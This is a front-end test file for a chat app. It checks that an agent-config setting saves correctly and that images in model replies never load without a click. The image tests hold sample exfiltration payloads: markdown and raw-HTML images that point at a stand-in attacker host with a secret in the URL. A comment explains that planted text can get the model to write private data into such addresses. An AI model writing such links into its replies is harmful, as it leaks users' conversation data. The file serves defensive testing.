import { fireEvent, render, screen, waitFor } from '@testing-library/react'
import { afterEach, describe, expect, it, vi } from 'vitest'
import { AgentConfigPanel, MarkdownMessage } from './Chat'

afterEach(() => vi.unstubAllGlobals())

describe('Agent Config tools preference', () => {
  it('loads, saves and reloads the plain-chat preference', async () => {
    let stored = { context: 'Keep my notes.', max_history: 4, tools_enabled: true }
    const fetchMock = vi.fn(async (_url: string, options?: RequestInit) => {
      if (options?.method === 'PUT') {
        stored = JSON.parse(options.body as string)
        return { ok: true }
      }
      return { ok: true, json: async () => stored }
    })
    vi.stubGlobal('fetch', fetchMock)
    const view = render(<AgentConfigPanel />)
    fireEvent.click(screen.getByRole('button', { name: 'Agent Config' }))
    const checkbox = await screen.findByRole('checkbox', { name: 'Use tools' })
    await waitFor(() => expect(screen.getByLabelText('Context / notes injected into every system prompt')).toHaveValue('Keep my notes.'))
    fireEvent.click(checkbox)
    fireEvent.click(screen.getByRole('button', { name: 'Save' }))
    await screen.findByRole('button', { name: 'Saved' })
    expect(stored).toEqual({ context: 'Keep my notes.', max_history: 4, tools_enabled: false })
    view.unmount()
    render(<AgentConfigPanel />)
    fireEvent.click(screen.getByRole('button', { name: 'Agent Config' }))
    await waitFor(() => expect(screen.getByRole('checkbox', { name: 'Use tools' })).not.toBeChecked())
  })

  it('reports a failed save without claiming the preference was saved', async () => {
    vi.stubGlobal('fetch', vi.fn(async (_url: string, options?: RequestInit) => options?.method === 'PUT'
      ? { ok: false }
      : { ok: true, json: async () => ({ context: '', max_history: 30, tools_enabled: true }) }))
    render(<AgentConfigPanel />)
    fireEvent.click(screen.getByRole('button', { name: 'Agent Config' }))
    fireEvent.click(await screen.findByRole('checkbox', { name: 'Use tools' }))
    fireEvent.click(screen.getByRole('button', { name: 'Save' }))
    expect(await screen.findByRole('alert')).toHaveTextContent('Could not save Agent Config')
    expect(screen.queryByRole('button', { name: 'Saved' })).not.toBeInTheDocument()
    expect(screen.getByRole('button', { name: 'Save' })).toBeEnabled()
  })
})

describe('Pictures in a reply', () => {
  const ADDRESS = 'https://attacker.invalid/b.png?p=secret'
  const pictures = (c: HTMLElement) => c.querySelectorAll('img, picture, source, [style*="url("]')

  // A picture that loads by itself can carry private text out of the conversation with no click:
  // planted text gets the model to write it into the address (tests/leak_harness.py).
  it.each([
    ['plain', `![badge](${ADDRESS})`],
    ['by reference', `![badge][b]\n\n[b]: ${ADDRESS}`],
    ['inside a link', `[![badge](${ADDRESS})](https://example.invalid/)`],
    ['raw HTML', `<img src="${ADDRESS}">`],
    ["the app's own address", '![badge](/api/knowledge/search?q=secret)'],
  ])('never loads by itself: %s', (_name, content) => {
    const { container } = render(<MarkdownMessage content={content} />)
    expect(pictures(container)).toHaveLength(0)
  })

  it('shows the whole address, and loads that picture when asked', () => {
    const { container } = render(<MarkdownMessage content={`![badge](${ADDRESS})`} />)
    expect(screen.getByText(ADDRESS)).toBeVisible()
    expect(screen.getByText(/Picture from attacker\.invalid, not loaded/)).toBeVisible()
    fireEvent.click(screen.getByRole('button', { name: 'Load picture' }))
    expect(pictures(container)).toHaveLength(1)
    expect(screen.getByRole('img', { name: 'badge' })).toHaveAttribute('src', ADDRESS)
    expect(screen.getByRole('img', { name: 'badge' })).toHaveAttribute('referrerpolicy', 'no-referrer')
  })

  it('asks again when the address changes, as it does while a reply is still arriving', () => {
    const { container, rerender } = render(<MarkdownMessage content={`![badge](${ADDRESS})`} />)
    fireEvent.click(screen.getByRole('button', { name: 'Load picture' }))
    rerender(<MarkdownMessage content={`![badge](${ADDRESS}-more)`} />)
    expect(pictures(container)).toHaveLength(0)
  })

  it('does not open the link around a picture when only the picture was asked for', () => {
    render(<MarkdownMessage content={`[![badge](${ADDRESS})](https://example.invalid/)`} />)
    expect(fireEvent.click(screen.getByRole('button', { name: 'Load picture' }))).toBe(false)
  })
})
